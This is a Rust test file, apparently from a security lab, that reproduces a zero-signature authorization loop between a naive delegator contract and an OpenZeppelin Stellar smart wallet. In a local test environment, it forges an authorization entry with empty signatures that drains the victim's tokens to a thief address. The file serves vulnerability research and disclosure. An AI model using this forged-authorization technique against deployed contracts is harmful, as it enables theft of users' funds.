//! The zero-signature loop, reproduced with unmodified OpenZeppelin code.
extern crate std;

use loop_lab_naive_delegator::{NaiveDelegator, NaiveDelegatorClient};
use soroban_sdk::{
    map,
    testutils::{Address as _, Ledger},
    token::{StellarAssetClient, TokenClient},
    vec,
    xdr::{
        InvokeContractArgs, ScAddress, ScSymbol, ScVal, SorobanAddressCredentials,
        SorobanAddressCredentialsWithDelegates, SorobanAuthorizationEntry,
        SorobanAuthorizedFunction, SorobanAuthorizedInvocation, SorobanCredentials,
        SorobanDelegateSignature, VecM,
    },
    Address, Bytes, Env, IntoVal, TryFromVal, Val,
};
use stellar_accounts::smart_account::{AuthPayload, Signer};

use crate::OzWallet;

fn sc(a: &Address) -> ScAddress {
    a.into()
}

fn scval<T: IntoVal<Env, Val>>(env: &Env, v: T) -> ScVal {
    let v: Val = v.into_val(env);
    ScVal::try_from_val(env, &v).unwrap()
}

struct Lab {
    env: Env,
    victim: Address,
    oz: Address,
    token: Address,
    thief: Address,
}

/// The victim delegates to the OpenZeppelin wallet, and the wallet lists the
/// victim as a `Delegated` signer: each can vouch for the other.
fn lab() -> Lab {
    let env = Env::default();
    env.ledger().set_sequence_number(10);
    let victim = env.register(NaiveDelegator, (soroban_sdk::Vec::<Address>::new(&env),));
    let oz = env.register(OzWallet, (vec![&env, Signer::Delegated(victim.clone())],));
    NaiveDelegatorClient::new(&env, &victim).add_signer_unchecked(&oz);
    let token = env
        .register_stellar_asset_contract_v2(Address::generate(&env))
        .address();
    env.mock_all_auths();
    StellarAssetClient::new(&env, &token).mint(&victim, &1_000);
    env.set_auths(&[]);
    Lab {
        thief: Address::generate(&env),
        env,
        victim,
        oz,
        token,
    }
}

/// The thief's authorization: the victim, "approved" by the OpenZeppelin
/// wallet, whose "signature" names `Delegated(victim)` with empty bytes.
fn steal(l: &Lab, rule_id: u32) -> bool {
    let env = &l.env;
    let oz_payload = AuthPayload {
        signers: map![env, (Signer::Delegated(l.victim.clone()), Bytes::new(env))],
        context_rule_ids: vec![env, rule_id],
    };
    env.set_auths(&[SorobanAuthorizationEntry {
        credentials: SorobanCredentials::AddressWithDelegates(
            SorobanAddressCredentialsWithDelegates {
                address_credentials: SorobanAddressCredentials {
                    address: sc(&l.victim),
                    nonce: 1,
                    signature_expiration_ledger: 100,
                    signature: ScVal::Void,
                },
                delegates: std::vec![SorobanDelegateSignature {
                    address: sc(&l.oz),
                    signature: scval(env, oz_payload),
                    nested_delegates: VecM::default(),
                }]
                .try_into()
                .unwrap(),
            },
        ),
        root_invocation: SorobanAuthorizedInvocation {
            function: SorobanAuthorizedFunction::ContractFn(InvokeContractArgs {
                contract_address: sc(&l.token),
                function_name: ScSymbol("transfer".try_into().unwrap()),
                args: std::vec![
                    ScVal::Address(sc(&l.victim)),
                    ScVal::Address(sc(&l.thief)),
                    scval(env, 1_000i128),
                ]
                .try_into()
                .unwrap(),
            }),
            sub_invocations: VecM::default(),
        },
    }]);
    TokenClient::new(env, &l.token)
        .try_transfer(&l.victim, &l.thief, &1_000)
        .is_ok()
}

#[test]
fn the_victim_is_drained_with_zero_signatures() {
    let l = lab();
    assert!(steal(&l, 0));
    assert_eq!(TokenClient::new(&l.env, &l.token).balance(&l.thief), 1_000);
}

#[test]
fn control_openzeppelin_checks_really_run() {
    // A context rule that doesn't exist: OpenZeppelin refuses, so the drain
    // above went through its real checks.
    let l = lab();
    assert!(!steal(&l, 42));
}
